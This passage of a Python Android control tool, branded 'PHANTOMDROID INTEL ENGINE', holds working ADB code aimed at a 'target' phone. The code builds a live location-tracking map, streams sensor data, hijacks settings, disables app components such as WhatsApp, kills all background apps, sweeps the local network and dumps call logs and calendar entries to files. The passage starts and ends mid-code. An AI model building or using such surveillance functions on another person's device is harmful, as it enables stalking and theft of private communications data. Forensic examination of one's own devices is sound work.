  .source-badge{{background:#001a1a;border:1px solid #00ff88;border-radius:4px;padding:6px 15px;font-size:11px;color:#00ff88;letter-spacing:1px;box-shadow:inset 0 0 10px #00ff8855;}}
  
  #panels{{display:flex;flex:1;overflow:hidden;position:relative;transition:all 0.3s ease;}}
  
  .panel{{flex:1;position:relative;transition:all 0.3s ease;}}
  #map-panel{{border-right:2px solid #ff003355;}}
  #globe-panel{{background:radial-gradient(circle at center, #001122 0%, #000000 100%);display:flex;flex-direction:column;}}
  
  /* Fullscreen logic */
  #panels.fs-map #globe-panel {{display:none;}}
  #panels.fs-map #map-panel {{border-right:none;}}
  
  #panels.fs-globe #map-panel {{display:none;}}
  
  #map{{width:100%;height:100%;filter:contrast(1.2) saturate(1.5) sepia(0.3) hue-rotate(-10deg);}}
  #globe-canvas{{flex:1;display:block;width:100%;height:100%;}}
  
  .panel-controls {{position:absolute;top:15px;right:20px;z-index:1001;display:flex;gap:10px;}}
  .btn-control {{background:#000;border:1px solid #ff0033;color:#ff0033;font-family:'Orbitron',monospace;padding:5px 10px;cursor:pointer;border-radius:3px;font-size:12px;transition:all 0.2s;box-shadow:0 0 10px #ff003355;}}
  .btn-control:hover {{background:#ff0033;color:#000;box-shadow:0 0 20px #ff0033;}}
  
  .panel-label{{position:absolute;top:15px;left:50%;transform:translateX(-50%);background:#000000cc;border:1px solid #00ccff;border-radius:20px;padding:6px 20px;font-family:'Orbitron',monospace;font-size:12px;letter-spacing:3px;color:#00ccff;z-index:1000;pointer-events:none;text-shadow:0 0 10px #00ccff;box-shadow:0 0 15px #00ccff55;}}
  .panel-label.alert{{border-color:#ff0033;color:#ff0033;text-shadow:0 0 15px #ff0033;box-shadow:0 0 20px #ff003388;}}
  
  #info-panel{{position:absolute;bottom:20px;left:50%;transform:translateX(-50%);background:#1a0000dd;border:2px solid #ff0033;border-radius:8px;padding:15px 30px;z-index:1000;text-align:center;backdrop-filter:blur(10px);box-shadow:0 0 30px #ff003366;}}
  #info-panel .title{{font-size:14px;color:#ff0033;letter-spacing:4px;font-family:'Orbitron',monospace;animation:blink 1s infinite;}}
  #info-panel .val{{color:#ffffff;font-size:20px;font-weight:bold;text-shadow:0 0 15px #ff0033;margin:8px 0;font-family:'Orbitron',monospace;}}
  #info-panel .sub{{font-size:11px;color:#ff6666;letter-spacing:2px;}}
  
  #statusbar{{background:#000000;border-top:1px solid #ff003355;padding:6px 20px;display:flex;gap:25px;font-size:11px;color:#ff3333;flex-shrink:0;letter-spacing:1px;}}
  #statusbar span{{display:flex;align-items:center;}}
  #statusbar span::before{{content:"\u25B6";margin-right:6px;color:#ff0033;font-size:10px;}}
  
  .leaflet-container{{background:#050505 !important;}}
  
  /* CROSSHAIR CENTER */
  .crosshair-overlay {{
    position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%);
    width: 60px; height: 60px; pointer-events: none; z-index: 1000;
  }}
  .crosshair-overlay::before {{
    content: ''; position: absolute; top: 0; left: 29px; width: 2px; height: 60px; background: rgba(255,0,51,0.5);
  }}
  .crosshair-overlay::after {{
    content: ''; position: absolute; top: 29px; left: 0; width: 60px; height: 2px; background: rgba(255,0,51,0.5);
  }}
</style>
</head>
<body>
<div id="topbar">
  <h1>&#9888; TARGET LOCKED :: REAL-TIME TRACKING</h1>
  <div class="coord-badge" id="top-coord">LAT: FETCHING... &nbsp;|&nbsp; LON: FETCHING...</div>
  <div class="source-badge" id="top-src">SOURCE: CONNECTING...</div>
</div>
<div id="panels">
  <div id="map-panel" class="panel">
    <div class="panel-label">&#11044; SATELLITE TACTICAL MAP</div>
    <div class="panel-controls">
      <button class="btn-control" onclick="toggleFullscreen('map')">[ FULLSCREEN ]</button>
      <button class="btn-control" onclick="resetPanels()">[ MINIMIZE ]</button>
    </div>
    <div class="crosshair-overlay"></div>
    <div id="map"></div>
  </div>
  <div id="globe-panel" class="panel">
    <div class="panel-label alert" style="z-index:10;">&#9679; 3D GLOBAL TRACKER</div>
    <div class="panel-controls">
      <button class="btn-control" onclick="toggleFullscreen('globe')">[ FULLSCREEN ]</button>
      <button class="btn-control" onclick="resetPanels()">[ MINIMIZE ]</button>
    </div>
    <canvas id="globe-canvas"></canvas>
    <div id="info-panel">
      <div class="title">TARGET ACQUIRED</div>
      <div class="val" id="globe-val">--&#176;N &nbsp; --&#176;E</div>
      <div class="sub" id="globe-sub">SYNCHRONIZING TELEMETRY...</div>
    </div>
  </div>
</div>
<div id="statusbar">
  <span>PHANTOMDROID INTEL ENGINE</span>
  <span id="stat-lbl">TARGET: SCANNING...</span>
  <span id="stat-coord">COORDS: PENDING</span>
  <span id="stat-acc">ACCURACY: MEASURING</span>
  <span id="clock" style="margin-left:auto;">--:--:--</span>
</div>

<script>
// === UI TOGGLES ===
function toggleFullscreen(mode) {{
  document.getElementById('panels').className = (mode === 'map') ? 'fs-map' : 'fs-globe';
  setTimeout(() => {{
    map.invalidateSize();
    resize();
  }}, 350);
}}
function resetPanels() {{
  document.getElementById('panels').className = '';
  setTimeout(() => {{
    map.invalidateSize();
    resize();
  }}, 350);
}}

// === VARIABLES ===
// Load default from python string interpolation first (as a safe fallback)
let currentLat = {lat}; 
let currentLon = {lon};
let currentAcc = {accuracy};
let dataLoaded = false;

// Attempt to read from map_data.json via a local HTTP fetch,
// OR if this file is opened locally without a server (file:///), 
// we MUST inject the JSON data directly.
// The easiest way to handle file:/// is to have python update the HTML with the real data!

// Update UI Function
function updateUI(lat, lon, acc, label, source) {{
    currentLat = lat; currentLon = lon; currentAcc = acc;
    
    // Animate Map
    map.flyTo([lat, lon], 16, {{animate: true, duration: 1.5}});
    marker2d.setLatLng([lat, lon]);
    accCircle.setLatLng([lat, lon]);
    accCircle.setRadius(acc);
    
    // Update Labels
    document.getElementById('top-coord').innerHTML = `LAT: ${{lat.toFixed(6)}} &nbsp;|&nbsp; LON: ${{lon.toFixed(6)}}`;
    document.getElementById('top-src').innerText = `SOURCE: ${{source}}`;
    document.getElementById('globe-val').innerHTML = `${{lat.toFixed(6)}}&#176;N &nbsp; ${{lon.toFixed(6)}}&#176;E`;
    document.getElementById('globe-sub').innerText = label;
    document.getElementById('stat-lbl').innerText = `TARGET: ${{label}}`;
    document.getElementById('stat-coord').innerText = `COORDS: ${{lat.toFixed(6)}}, ${{lon.toFixed(6)}}`;
    document.getElementById('stat-acc').innerText = `ACCURACY: ~${{acc}}m`;
    
    // Update Globe
    targetRotY = -lon * Math.PI/180;
    targetRotX = -lat * Math.PI/180 * 0.5;
    
    const newPos = latLonToVec3(lat, lon, 1.02);
    const newPosRing = latLonToVec3(lat, lon, 1.021);
    marker3d.position.copy(newPos);
    ring.position.copy(newPosRing);
    ring.lookAt(new THREE.Vector3(0,0,0));
    beam.position.copy(newPosRing);
    beam.lookAt(new THREE.Vector3(0,0,0));
    beam.rotateX(Math.PI/2);
}}

// === 2D MAP ===
const map = L.map('map', {{zoomControl: false, attributionControl: false}}).setView([currentLat, currentLon], 16);
L.control.zoom({{position:'bottomleft'}}).addTo(map);

let satLayer = L.tileLayer('https://server.arcgisonline.com/ArcGIS/rest/services/World_Imagery/MapServer/tile/{{z}}/{{y}}/{{x}}',{{maxZoom:19}}).addTo(map);

let accCircle = L.circle([currentLat, currentLon], {{radius:currentAcc,color:'#ff0033',fillColor:'#ff003322',fillOpacity:0.3,weight:2,dashArray:'10,10'}}).addTo(map);

const pulseIcon = L.divIcon({{
  className:'',
  html:`<div style="position:relative;width:30px;height:30px;">
    <div style="position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:8px;height:8px;background:#fff;border-radius:50%;box-shadow:0 0 10px #fff;z-index:3;"></div>
    <div style="position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:18px;height:18px;background:#ff0033;border-radius:50%;box-shadow:0 0 20px #ff0033,0 0 40px #ff0033;z-index:2;"></div>
    <div style="position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:40px;height:40px;border:2px solid #ff0033;border-radius:50%;animation:ripple 1s infinite;"></div>
    <div style="position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);width:70px;height:70px;border:1px dashed #ff0033aa;border-radius:50%;animation:spin 4s linear infinite;"></div>
  </div>
  <style>
    @keyframes ripple{{0%{{transform:translate(-50%,-50%) scale(0.5);opacity:1;}}100%{{transform:translate(-50%,-50%) scale(2.5);opacity:0;}}}}
    @keyframes spin{{0%{{transform:translate(-50%,-50%) rotate(0deg);}}100%{{transform:translate(-50%,-50%) rotate(360deg);}}}}
  </style>`,
  iconSize:[30,30], iconAnchor:[15,15]
}});
let marker2d = L.marker([currentLat, currentLon], {{icon:pulseIcon}}).addTo(map);

// === 3D GLOBE ===
const canvas = document.getElementById('globe-canvas');
const renderer = new THREE.WebGLRenderer({{canvas, antialias:true, alpha:true}});
renderer.setPixelRatio(window.devicePixelRatio);
const scene = new THREE.Scene();

const camera = new THREE.PerspectiveCamera(45, 1, 0.1, 1000);
camera.position.z = 8.0; 
let targetCameraZ = 1.4; // Zoom all the way into the action!

canvas.addEventListener('wheel', e => {{
  e.preventDefault();
  let zoomSpeed = 0.002;
  targetCameraZ += e.deltaY * zoomSpeed;
  targetCameraZ = Math.max(1.05, Math.min(targetCameraZ, 10.0));
}});

const geometry = new THREE.SphereGeometry(1, 64, 64);
const textureLoader = new THREE.TextureLoader();

// USE MESH_BASIC_MATERIAL SO THE EARTH MAP IS NOT AFFECTED BY LIGHTS
// THIS MAKES IT 100% SHARP, "GLOWING", AND VIBRANT FUTURISTIC!
const material = new THREE.MeshBasicMaterial({{
  color: 0xffffff
}});

// 4K NASA Night Map!
textureLoader.load('https://unpkg.com/three-globe/example/img/earth-night.jpg',
  tex => {{ 
    material.map = tex; 
    material.needsUpdate = true; 
  }}
);

const globe = new THREE.Mesh(geometry, material);
scene.add(globe);

// Cyan Atmosphere
const atmGeo = new THREE.SphereGeometry(1.02, 64, 64);
const atmMat = new THREE.MeshBasicMaterial({{
  color: 0x00aaff, transparent:true, opacity:0.15, side:THREE.BackSide, blending: THREE.AdditiveBlending
}});
scene.add(new THREE.Mesh(atmGeo, atmMat));

function latLonToVec3(lat, lon, r) {{
  const phi = (90-lat)*Math.PI/180;
  const theta = (lon+180)*Math.PI/180;
  return new THREE.Vector3(
    -r*Math.sin(phi)*Math.cos(theta),
    r*Math.cos(phi),
    r*Math.sin(phi)*Math.sin(theta)
  );
}}

let markerPos = latLonToVec3(currentLat, currentLon, 1.02);
const markerGeo = new THREE.SphereGeometry(0.012, 16, 16);
const markerMat = new THREE.MeshBasicMaterial({{color:0xffffff}});
const marker3d = new THREE.Mesh(markerGeo, markerMat);
marker3d.position.copy(markerPos);
scene.add(marker3d);

const beamGeo = new THREE.CylinderGeometry(0.005, 0.005, 0.4, 16);
beamGeo.translate(0, 0.2, 0);
const beamMat = new THREE.MeshBasicMaterial({{color:0xff0033, transparent:true, opacity:0.8, blending:THREE.AdditiveBlending}});
const beam = new THREE.Mesh(beamGeo, beamMat);
beam.position.copy(markerPos);
beam.lookAt(new THREE.Vector3(0,0,0));
beam.rotateX(Math.PI/2);
scene.add(beam);

const ringGeo = new THREE.RingGeometry(0.03, 0.06, 32);
const ringMat = new THREE.MeshBasicMaterial({{color:0xff0033,side:THREE.DoubleSide,transparent:true,opacity:0.9, blending:THREE.AdditiveBlending}});
const ring = new THREE.Mesh(ringGeo, ringMat);
ring.position.copy(markerPos);
ring.lookAt(new THREE.Vector3(0,0,0));
scene.add(ring);

let targetRotY = -currentLon * Math.PI/180;
let targetRotX = -currentLat * Math.PI/180 * 0.5;

let rotY = targetRotY + Math.PI * 6.0; 
let rotX = targetRotX - 1.5;
let isDragging = false, lastX=0, lastY=0;

canvas.addEventListener('mousedown', e => {{ isDragging=true; lastX=e.clientX; lastY=e.clientY; }});
window.addEventListener('mouseup', () => isDragging=false);
window.addEventListener('mousemove', e => {{
  if(!isDragging) return;
  rotY += (e.clientX-lastX)*0.005; rotX += (e.clientY-lastY)*0.005;
  rotX = Math.max(-Math.PI/2, Math.min(Math.PI/2, rotX));
  lastX=e.clientX; lastY=e.clientY;
}});

function resize() {{
  const panel = document.getElementById('globe-panel');
  const w = panel.clientWidth;
  const h = panel.clientHeight;
  renderer.setSize(w, h, false);
  camera.aspect = w/h; camera.updateProjectionMatrix();
}}
resize();
window.addEventListener('resize', resize);

let frame=0;
function animate() {{
  requestAnimationFrame(animate);
  frame++;
  
  if(!isDragging) {{
    rotY += (targetRotY - rotY) * 0.04;
    rotX += (targetRotX - rotX) * 0.04;
  }}
  
  if(Math.abs(camera.position.z - targetCameraZ) > 0.001) {{
    camera.position.z += (targetCameraZ - camera.position.z) * 0.1;
  }}
  
  globe.rotation.y = rotY; globe.rotation.x = rotX;
  
  const pulse = 1 + 0.8*Math.sin(frame*0.1);
  ring.scale.set(pulse,pulse,1);
  ringMat.opacity = 0.8-0.5*Math.sin(frame*0.1);
  beamMat.opacity = 0.6+0.4*Math.sin(frame*0.2);
  
  marker3d.rotation.y = rotY; marker3d.rotation.x = rotX;
  ring.rotation.y = rotY; ring.rotation.x = rotX;
  beam.rotation.y = rotY; beam.rotation.x = rotX;
  
  renderer.render(scene,camera);
}}
animate();

// Initialize UI immediately with the python-injected variables
// This guarantees we don't show "FETCHING..." if the browser blocks map_data.json via file:// CORS.
setTimeout(() => {{
  updateUI(currentLat, currentLon, currentAcc, "{label}", "{source}");
}}, 100);

// Set interval to simulate real-time updates if we are using an HTTP server.
// Note: If opened via file:///, browsers block fetch() to local json files due to CORS security.
setInterval(async () => {{
  try {{
    const res = await fetch('http://localhost:8000/map_data.json?t=' + new Date().getTime());
    if(res.ok) {{
      const data = await res.json();
      if(data.lat && data.lon) {{
         updateUI(data.lat, data.lon, data.acc || 50, data.label || "TARGET", data.source || "GPS");
      }}
    }}
  }} catch(e) {{
    // Silent fail if CORS blocks it
  }}
}}, 2000);

// Clock
setInterval(() => {{ document.getElementById('clock').textContent = new Date().toLocaleTimeString(); }}, 1000);
</script>
</body>
</html>"""

    try:
        with open(html_file, 'w', encoding='utf-8') as f:
            f.write(html)
        import webbrowser as _wb
        # Note: We now open it via the local python server we just started!
        _wb.open(f"http://localhost:8000/geo_trace_map.html")
        return True, f"GEO TRACE Map opened in browser via local HTTP server!\nURL: http://localhost:8000/geo_trace_map.html"
    except Exception as e:
        return False, f"Failed to generate map: {str(e)}"






# ============================================================
# PHASE 11: SYSTEM OVERRIDE - DEEP TELEMETRY & MANIPULATION
# ============================================================

def sys_sensor_telemetry(sensor_type, duration=10, device_id=None):
    """Spawns a real-time sensor telemetry stream in a new window."""
    script_name = "sensor_telemetry.py"
    device_arg = f'"{device_id}"' if device_id else 'None'
    script_content = f"""
import subprocess
import time
import sys
from datetime import datetime

device_id = {device_arg}
sensor_type = "{sensor_type}"
duration = {duration}

def get_sensor_data():
    cmd = ["adb"]
    if device_id: cmd += ["-s", device_id]
    cmd += ["shell", "dumpsys", "sensorservice"]
    r = subprocess.run(cmd, capture_output=True, text=True, encoding='utf-8', errors='replace')
    return r.stdout

print("======================================================")
print("       [ HARDWARE SENSOR TELEMETRY ACTIVE ]           ")
print("======================================================")
print(f"Target Sensor : {{sensor_type}}")
print(f"Duration      : {{duration}} seconds")
print("Streaming live physical telemetry from target...")
print("======================================================\\n")

start_time = time.time()
try:
    while time.time() - start_time < duration:
        out = get_sensor_data()
        lines = out.splitlines()
        extracted = []
        capture = False
        
        # Very basic parsing based on sensor dumpsys output structure
        for line in lines:
            if "last" in line.lower() and sensor_type.lower() in line.lower():
                extracted.append(line.strip())
            elif "Connection" in line:
                pass # skip
                
        now = datetime.now().strftime("%H:%M:%S.%f")[:-3]
        if extracted:
            print(f"[{{now}}] {{extracted[0]}}")
        else:
            print(f"[{{now}}] Polling {{sensor_type}}... No active values found. (Sensor might be asleep)")
            
        time.sleep(0.5)
except KeyboardInterrupt:
    pass

print("\\n[+] Telemetry stream ended.")
input("Press Enter to close...")
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c", f"title SYSTEM OVERRIDE: Telemetry && python {script_name}"], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "Sensor Telemetry", "-e", f"python3 {script_name}"])
        return True, f"Telemetry stream spawned for {sensor_type}!"
    except Exception as e:
        return False, str(e)

def sys_settings_hijack(setting_type, action, device_id=None):
    """Modifies global/secure system settings like Immersive Mode or Dark Mode."""
    if setting_type == "immersive":
        val = "immersive.full=*" if action == "enable" else "immersive.full="
        args = ["-s", device_id, "shell", "settings", "put", "global", "policy_control", val] if device_id else [
            "shell", "settings", "put", "global", "policy_control", val]
        stdout, stderr, code = run_adb_command(args)
        if code == 0:
            return True, f"Immersive Mode {'ENABLED (Status bar hidden)' if action == 'enable' else 'DISABLED (Restored)'}."
        return False, f"Failed: {stderr}"
        
    elif setting_type == "dark_mode":
        val = "2" if action == "enable" else "1"
        args = ["-s", device_id, "shell", "settings", "put", "secure", "ui_night_mode", val] if device_id else [
            "shell", "settings", "put", "secure", "ui_night_mode", val]
        stdout, stderr, code = run_adb_command(args)
        if code == 0:
            return True, f"Dark Mode {'FORCED ON' if action == 'enable' else 'FORCED OFF'}."
        return False, f"Failed: {stderr}"
        
    return False, "Unknown setting type."

def sys_disable_component(package, component, action, device_id=None):
    """Disables or enables a specific app component (activity/service/receiver)."""
    # format: com.whatsapp/.Main
    full_target = f"{package}/{component}"
    cmd_action = "disable" if action == "disable" else "enable"
    args = ["-s", device_id, "shell", "pm", cmd_action, full_target] if device_id else [
        "shell", "pm", cmd_action, full_target]
    
    stdout, stderr, code = run_adb_command(args)
    if code == 0 and "success" in stdout.lower() or "new state" in stdout.lower():
        return True, f"Component {full_target} successfully {cmd_action}d!"
    return False, f"Component Hijack failed (may require root or device owner): {stdout or stderr}"

def sys_ram_purge(device_id=None):
    """Kills all background processes to free RAM."""
    args = ["-s", device_id, "shell", "am", "kill-all"] if device_id else ["shell", "am", "kill-all"]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, "RAM Purge successful! Mass termination signal sent to all background apps."
    return False, f"RAM Purge failed: {stderr}"


# ============================================================
# PHASE 12: APP INTELLIGENCE — DEEP INSPECTOR & STORAGE
# ============================================================

def deep_app_inspector(package_name, device_id=None):
    """Dumps all permissions, activities, services, and receivers for a specific package."""
    results = []

    # dumpsys package for full manifest info
    args = ["-s", device_id, "shell", "dumpsys", "package", package_name] if device_id else ["shell", "dumpsys", "package", package_name]
    stdout, stderr, code = run_adb_command(args)
    if code != 0 or not stdout.strip():
        return False, f"Package '{package_name}' not found or ADB error: {stderr}"

    # Parse key sections
    lines = stdout.splitlines()
    sections = {
        "PERMISSIONS": [],
        "ACTIVITIES": [],
        "SERVICES": [],
        "RECEIVERS": [],
        "VERSION": [],
    }
    current = None
    for line in lines:
        stripped = line.strip()
        if "declared permissions:" in stripped.lower() or "requested permissions:" in stripped.lower():
            current = "PERMISSIONS"
        elif "activities:" in stripped.lower():
            current = "ACTIVITIES"
        elif "services:" in stripped.lower():
            current = "SERVICES"
        elif "receivers:" in stripped.lower():
            current = "RECEIVERS"
        elif "versionname=" in stripped.lower() or "versioncode=" in stripped.lower():
            current = "VERSION"

        if current and stripped:
            sections[current].append(stripped)

    # Also extract version directly
    import re as _re
    ver_match = _re.search(r'versionName=([\S]+)', stdout)
    code_match = _re.search(r'versionCode=(\d+)', stdout)
    first_install = _re.search(r'firstInstallTime=([\S]+)', stdout)
    last_update = _re.search(r'lastUpdateTime=([\S]+)', stdout)

    output_lines = [
        f"=== DEEP APP INSPECTOR: {package_name} ===\n",
        f"  Version Name : {ver_match.group(1) if ver_match else 'N/A'}",
        f"  Version Code : {code_match.group(1) if code_match else 'N/A'}",
        f"  First Install: {first_install.group(1) if first_install else 'N/A'}",
        f"  Last Updated : {last_update.group(1) if last_update else 'N/A'}",
        "",
    ]

    for section, items in sections.items():
        if items:
            output_lines.append(f"--- {section} ({len(items)}) ---")
            output_lines.extend(f"  {i}" for i in items[:20])  # Limit to 20 per section
            if len(items) > 20:
                output_lines.append(f"  ... and {len(items)-20} more")
            output_lines.append("")

    return True, "\n".join(output_lines)


def app_storage_analyzer(device_id=None):
    """Lists all installed apps with their data size, cache, and APK size."""
    # Get list of all packages
    args_pkgs = ["-s", device_id, "shell", "pm", "list", "packages"] if device_id else ["shell", "pm", "list", "packages"]
    stdout_pkgs, _, code_pkgs = run_adb_command(args_pkgs)
    if code_pkgs != 0:
        return False, "Failed to list packages."

    packages = [l.replace("package:", "").strip() for l in stdout_pkgs.splitlines() if l.startswith("package:")]

    # Get dumpsys diskstats for storage info
    args_disk = ["-s", device_id, "shell", "dumpsys", "diskstats"] if device_id else ["shell", "dumpsys", "diskstats"]
    stdout_disk, _, _ = run_adb_command(args_disk)

    # Get individual package sizes via dumpsys package
    results = []
    results.append(f"=== APP STORAGE ANALYZER === ({len(packages)} apps total)\n")
    results.append(f"{'PACKAGE':<45} {'DATA':>10} {'CACHE':>10}")
    results.append("-" * 70)

    # Use df on /data/data for quick size estimation
    args_df = ["-s", device_id, "shell", "du", "-sh", "/data/data/*"] if device_id else ["shell", "du", "-sh", "/data/data/*"]
    stdout_df, _, code_df = run_adb_command(args_df)

    size_map = {}
    if code_df == 0:
        for line in stdout_df.splitlines():
            parts = line.split()
            if len(parts) == 2:
                size, path = parts
                pkg = path.split("/")[-1]
                size_map[pkg] = size

    for pkg in sorted(packages)[:50]:  # Limit to 50 for readability
        data_size = size_map.get(pkg, "N/A")
        results.append(f"  {pkg:<43} {data_size:>10} {'---':>10}")

    if len(packages) > 50:
        results.append(f"\n  ... and {len(packages)-50} more apps")

    # Add disk stats summary
    if stdout_disk:
        import re as _re
        data_free = _re.search(r'Data-Free: (\d+)', stdout_disk)
        data_total = _re.search(r'Data-Total: (\d+)', stdout_disk)
        if data_free and data_total:
            free_mb = int(data_free.group(1)) // 1024
            total_mb = int(data_total.group(1)) // 1024
            results.append(f"\n=== DISK SUMMARY ===")
            results.append(f"  Internal Storage: {free_mb} MB free / {total_mb} MB total")

    return True, "\n".join(results)


# ============================================================
# PHASE 13: NETWORK INTELLIGENCE — SCANNER & MONITOR
# ============================================================

def network_scanner(device_id=None):
    """Scans the local network subnet for active hosts using ping sweep from the device."""
    # First get device IP
    args_ip = ["-s", device_id, "shell", "ip", "route"] if device_id else ["shell", "ip", "route"]
    stdout_ip, _, code_ip = run_adb_command(args_ip)

    device_ip = None
    subnet = None
    if code_ip == 0:
        import re as _re
        for line in stdout_ip.splitlines():
            if "wlan" in line or "ap" in line:
                m = _re.search(r'src\s+([\d.]+)', line)
                if m:
                    device_ip = m.group(1)
                    parts = device_ip.split(".")
                    if len(parts) == 4:
                        subnet = f"{parts[0]}.{parts[1]}.{parts[2]}"
                    break

    if not device_ip or not subnet:
        return False, "Could not determine device IP/subnet. Ensure device is connected to WiFi."

    results = [
        f"=== NETWORK SCANNER ===",
        f"Device IP : {device_ip}",
        f"Scanning  : {subnet}.1 - {subnet}.254",
        f"Method    : ADB shell ping sweep\n",
        f"{'HOST IP':<20} {'STATUS':>10}",
        "-" * 35,
    ]

    # Spawn a scan script in a new window for speed
    script_name = "net_scanner.py"
    script_content = f"""
import subprocess
import sys
import time

subnet = "{subnet}"
results = []

print("=" * 50)
print(f"  [ NETWORK SCANNER — {subnet}.x ]")
print("=" * 50)
print(f"Scanning {subnet}.1 to {subnet}.254...")
print("This may take 2-3 minutes. Press Ctrl+C to stop.\\n")

cmd_base = ["adb"]
device_id = {f'"{device_id}"' if device_id else 'None'}
if device_id:
    cmd_base += ["-s", device_id]

found = []
for i in range(1, 255):
    ip = f"{{subnet}}.{{i}}"
    cmd = cmd_base + ["shell", "ping", "-c", "1", "-W", "1", ip]
    r = subprocess.run(cmd, capture_output=True, text=True, encoding='utf-8', errors='replace')
    if "1 received" in r.stdout or "1 packets received" in r.stdout:
        found.append(ip)
        print(f"  [ALIVE] {{ip}}", flush=True)
    else:
        print(f"  [    ] {{ip}}   \\r", end="", flush=True)

print(f"\\n\\n=== SCAN COMPLETE ===")
print(f"Found {{len(found)}} active hosts:")
for h in found:
    print(f"  ► {{h}}")
input("\\nPress Enter to exit...")
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        import subprocess as _sp
        if os.name == 'nt':
            _sp.Popen(["start", "cmd", "/c", f"title NETWORK SCANNER && python {script_name}"], shell=True)
        else:
            _sp.Popen(["xterm", "-T", "Network Scanner", "-e", f"python3 {script_name}"])
        return True, f"Network Scanner launched in new window!\nScanning {subnet}.1 - {subnet}.254\nDevice IP: {device_ip}"
    except Exception as e:
        return False, str(e)


def active_connections(device_id=None):
    """Displays all active TCP/UDP connections on the device."""
    results = []

    # Try netstat first (older Android)
    args_netstat = ["-s", device_id, "shell", "netstat", "-antp"] if device_id else ["shell", "netstat", "-antp"]
    stdout_ns, _, code_ns = run_adb_command(args_netstat)

    # Try ss (newer Android - socket statistics)
    args_ss = ["-s", device_id, "shell", "ss", "-antp"] if device_id else ["shell", "ss", "-antp"]
    stdout_ss, _, code_ss = run_adb_command(args_ss)

    # cat /proc/net/tcp as universal fallback
    args_tcp = ["-s", device_id, "shell", "cat", "/proc/net/tcp"] if device_id else ["shell", "cat", "/proc/net/tcp"]
    stdout_tcp, _, code_tcp = run_adb_command(args_tcp)

    results.append("=== ACTIVE NETWORK CONNECTIONS ===\n")

    if code_ns == 0 and stdout_ns.strip():
        results.append("--- netstat output ---")
        lines = [l for l in stdout_ns.splitlines() if l.strip() and "ESTABLISHED" in l or "LISTEN" in l or "TIME_WAIT" in l]
        results.extend(f"  {l}" for l in lines[:30])
        results.append("")

    elif code_ss == 0 and stdout_ss.strip():
        results.append("--- socket statistics (ss) ---")
        lines = stdout_ss.splitlines()
        results.extend(f"  {l}" for l in lines[:30])
        results.append("")

    if code_tcp == 0 and stdout_tcp.strip():
        import re as _re
        results.append("--- /proc/net/tcp (raw kernel table) ---")

        def hex_to_ip_port(hex_addr):
            try:
                addr, port = hex_addr.split(":")
                ip_int = int(addr, 16)
                ip = f"{ip_int & 0xFF}.{(ip_int >> 8) & 0xFF}.{(ip_int >> 16) & 0xFF}.{(ip_int >> 24) & 0xFF}"
                port_num = int(port, 16)
                return f"{ip}:{port_num}"
            except:
                return hex_addr

        state_map = {"01": "ESTABLISHED", "02": "SYN_SENT", "03": "SYN_RECV",
                     "04": "FIN_WAIT1", "05": "FIN_WAIT2", "06": "TIME_WAIT",
                     "07": "CLOSE", "08": "CLOSE_WAIT", "09": "LAST_ACK",
                     "0A": "LISTEN", "0B": "CLOSING"}

        results.append(f"  {'LOCAL':<25} {'REMOTE':<25} {'STATE'}")
        results.append("  " + "-" * 65)
        for line in stdout_tcp.splitlines()[1:21]:  # Skip header, limit 20
            parts = line.split()
            if len(parts) >= 4:
                local = hex_to_ip_port(parts[1])
                remote = hex_to_ip_port(parts[2])
                state = state_map.get(parts[3].upper(), parts[3])
                results.append(f"  {local:<25} {remote:<25} {state}")

    if not results or len(results) <= 1:
        return False, "Could not retrieve connection data. Ensure ADB access is authorized."

    return True, "\n".join(results)


# ============================================================
# PHASE 14: ADVANCED FORENSICS — CALL LOGS & CALENDAR
# ============================================================

def extract_call_logs(local_path, device_id=None):
    """Extracts call log history using ADB content provider."""
    args = ["-s", device_id, "shell", "content", "query",
            "--uri", "content://call_log/calls",
            "--projection", "number:date:duration:type:name"] if device_id else [
        "shell", "content", "query",
        "--uri", "content://call_log/calls",
        "--projection", "number:date:duration:type:name"]
    stdout, stderr, code = run_adb_command(args)

    if code != 0 or "Permission Denial" in stderr or "Permission Denial" in stdout:
        # Fallback: simpler query
        args2 = ["-s", device_id, "shell", "content", "query",
                 "--uri", "content://call_log/calls"] if device_id else [
            "shell", "content", "query", "--uri", "content://call_log/calls"]
        stdout, stderr, code = run_adb_command(args2)

    if code != 0 or not stdout.strip():
        return False, f"Failed to extract call logs (Permission denied or unsupported): {stderr}"

    # Format the output more readably
    import re as _re
    type_map = {"1": "INCOMING", "2": "OUTGOING", "3": "MISSED", "4": "VOICEMAIL", "5": "REJECTED"}
    lines = stdout.splitlines()
    formatted = ["=== CALL LOG DUMP ===\n"]

    for line in lines:
        if "Row:" in line:
            number = _re.search(r'number=([^,]+)', line)
            date = _re.search(r'date=(\d+)', line)
            duration = _re.search(r'duration=(\d+)', line)
            call_type = _re.search(r'type=(\d+)', line)
            name = _re.search(r'name=([^,\)]+)', line)

            num_str = number.group(1).strip() if number else "Unknown"
            name_str = name.group(1).strip() if name else ""
            type_str = type_map.get(call_type.group(1) if call_type else "0", "UNKNOWN")
            dur_str = f"{int(duration.group(1))//60}m {int(duration.group(1))%60}s" if duration else "0s"

            if date:
                from datetime import datetime as _dt
                try:
                    ts = _dt.fromtimestamp(int(date.group(1)) / 1000).strftime("%Y-%m-%d %H:%M:%S")
                except:
                    ts = date.group(1)
            else:
                ts = "Unknown"

            entry = f"[{type_str}] {num_str}"
            if name_str and name_str != "NULL":
                entry += f" ({name_str})"
            entry += f" | {ts} | Duration: {dur_str}"
            formatted.append(entry)

    if len(formatted) <= 1:
        formatted.append(stdout)  # Raw fallback

    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write("\n".join(formatted))
        return True, f"Call logs extracted to {local_path} ({len(formatted)-1} records)"
    except Exception as e:
        return False, f"Failed to save: {str(e)}"


def extract_calendar(local_path, device_id=None):
    """Extracts calendar events and notes using ADB content provider."""
    results = ["=== CALENDAR & NOTES DUMP ===\n"]

    # Calendar events
    args_cal = ["-s", device_id, "shell", "content", "query",
                "--uri", "content://com.android.calendar/events",
                "--projection", "title:description:dtstart:dtend:eventLocation"] if device_id else [
